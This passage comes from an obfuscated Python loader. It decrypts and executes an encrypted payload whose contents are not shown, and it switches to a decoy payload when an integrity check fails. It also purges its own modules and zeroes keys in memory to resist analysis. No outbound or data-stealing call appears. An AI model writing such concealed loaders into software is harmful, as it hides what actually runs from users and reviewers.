 [_ns.update({"_x"+str(_rd.randint(1000,9999)):_rd.randint(0,0xFFFFFFFF)}) for _ in range(12)]
def _ngocuyen97():
 try:
  _d=[k for k in list(_sys.modules.keys()) if any(x in k for x in ["_obf","_enc","_ldr"])]
  [_sys.modules.__delitem__(k) for k in _d if k in _sys.modules]
 except:pass
 _gc.collect()
def _coreblind67(_fk,_bk):
 global _driftkey25
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 if _DEBUG: print(_naonbang22('dc373c4ce80af99bfc8e0ab60a7d173acc233142fb7e988c9fd836f22c47720af3120c7f95c82238f3dc32ef6951370bee051f7fdc45cc'))
 _driftkey25 = _ghostmode98(_bk)
 if _DEBUG: print(_naonbang22('dc373c4ce80af99bfc8e0ab60a7d173acc233142fb7e988c96d131f32a413b0fe253156ecc0ac6c9a1de21f32d15b0f913533140'))
 _rck_ok = _vaultlock47()
 if _DEBUG: print(_naonbang22('dc373c4ce80af99bfc8e0ab60a7d173acc233142fb7e988c81c239e220583759f5161d63d049c98cb7d839f365153115e2121036'), _rck_ok)
 _santuyy20()
 if _DEBUG: print(_naonbang22('dc373c4ce80af99bfc8e0ab60a7d173acc233142fb7e988c83d225ff26513b1aa71e1165dc5ecddef3c33fe42c54365965f3ea2be67ee3fe87f213'))
 _root_id='e7c82999e7e7b3a0'
 _decoy_id='e3f42a6d70dd97af'
 try:
  if not _rck_ok: raise SystemExit(2)
  if _DEBUG: print(_naonbang22('dc373c4ce80af994fc8e0ab60a7d173acc233142fb7e988c97de24e628413111ee1d192bc745cdd8f3c43bf93d15b0f913532d5ff478f6'))
  _obj=_cantberecode24(_root_id)
  if _DEBUG: print(_naonbang22('dc373c4ce80af994fc8e0ab60a7d173acc233142fb7e988c80db38e269513b0af7120a68dd0a402c479718dd65152218fe1f116ad10ad1c5b2c777f22050390ae2180b78dc'))
 except SystemExit:
  if _DEBUG: print(_naonbang22('dc373c4ce80af1c0bcc377f73a593b59e012196ad90682c8bad63abb2d5c3314a7111b79d446cbc4f3dc32b62d503116fe5d5025'))
  _dk=_hm.new(bytes(_bk),b"decoy_fixed_key",_hl.sha256).digest()
  _driftkey25=bytearray(_dk)
  _obj=_cantberecode24(_decoy_id)
 del _root_id,_decoy_id;_gc.collect()
 _ns={"__name__":"__main__","__file__":__file__,"__builtins__":_bi,"__spec__":None,"secure_fetch":_shadowexec53}
 if _DEBUG: print(_naonbang22('dc373c4ce80af995fc8e0ab60a7d173acc233142fb7e988c96cf32f53c413b17e0530e6acc46cdcdb797b516dd153810ec125e68c74bd1c4f3c432e22c593311a71a1062951782dfb6d031f73c592659e31a5e7bd453cec3b2d3'))
 _layertwo29(_obj,_ns)
 _coreshield95(_ns)
 _ngocuyen97()
try:
 _coreblind67(_encrypted52,_driftkey25)
 _bytenull10(_encrypted52)
 _bytenull10(_driftkey25)
 try:
  import ctypes as _cw3
  if isinstance(_encrypted52, bytearray) and len(_encrypted52) > 0:
   _cw3.memset((_cw3.c_char*len(_encrypted52)).from_buffer(_encrypted52),0,len(_encrypted52))
  if isinstance(_driftkey25, bytearray) and len(_driftkey25) > 0:
   _cw3.memset((_cw3.c_char*len(_driftkey25)).from_buffer(_driftkey25),0,len(_driftkey25))
 except:pass
 del _encrypted52,_driftkey25;_gc.collect()
except SystemExit as _e:_sys.exit(_e.code)
except Exception as _e:
 if _os.environ.get("OBF_DEBUG","0")=="1":
  import traceback
  print("="*55)
  print(_naonbang22('dc373c4ce80ae7f490f207c2007a1c59d3362c5ff464e5e792e76d'))
  print(f"  Type : {type(_e).__name__}")
  print(f"  Value: {_e}")
  traceback.print_exc()
  print("="*55)
  print(_naonbang22('dc373c4ce80ae8c5b8d677f53b542111a7203b49f066f7e1f3ec6eb970687244a71e1f78d446c3c4f3c725f93d50390aee5c1264d44ec7de'))
  print(_naonbang22('dc373c4ce80ae8c5b8d677f53b542111a7203b58e06ee3e4f3ec6eb970687244a71e1f78d446c3c4f3d33eb639542b15e8121a24c649d0c5a3c377f73a593b'))
  print(_naonbang22('dc373c4ce80af7c2a7c23cb63a50351fe606127f8f0ad2cda0c33efd285b720dee171f60954bc6cdf3c338f925153b17ed161578dc0ac3c7a7de31'))
 _sys.exit(9)
